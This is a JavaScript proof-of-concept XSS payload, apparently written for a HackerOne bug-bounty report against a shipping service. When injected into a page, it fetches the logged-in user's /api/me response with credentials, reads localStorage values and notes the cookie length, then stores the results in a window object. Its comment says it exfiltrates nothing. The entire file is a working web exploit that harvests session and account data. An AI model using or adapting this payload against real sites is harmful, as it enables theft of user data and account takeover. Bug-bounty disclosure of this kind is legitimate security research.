/* HackerOne PoC - mugalatoogin - shippo-bbp. Harmless: no exfiltration, results kept in-page. */
(function(){
  try {
    window.MUGA_XSS = {
      executed: true,
      origin: location.origin,
      href: location.href,
      cookieLen: document.cookie.length,
      ts: Date.now()
    };
    // Prove same-origin privilege: read a cross-origin-protected, credentialed app response.
    fetch('/api/me', {credentials:'include'})
      .then(function(r){ return r.text().then(function(t){ window.MUGA_XSS.fetch = {status:r.status, body:t.slice(0,300)}; }); })
      .catch(function(e){ window.MUGA_XSS.fetch = {err:String(e)}; });
    try {
      var ls={}; for (var i=0;i<localStorage.length;i++){var k=localStorage.key(i); ls[k]=String(localStorage.getItem(k)).slice(0,80);} 
      window.MUGA_XSS.localStorageKeys = Object.keys(ls);
      window.MUGA_XSS.localStoragePreview = ls;
    } catch(e){ window.MUGA_XSS.lsErr=String(e); }
  } catch(e) { window.MUGA_XSS={err:String(e)}; }
})();
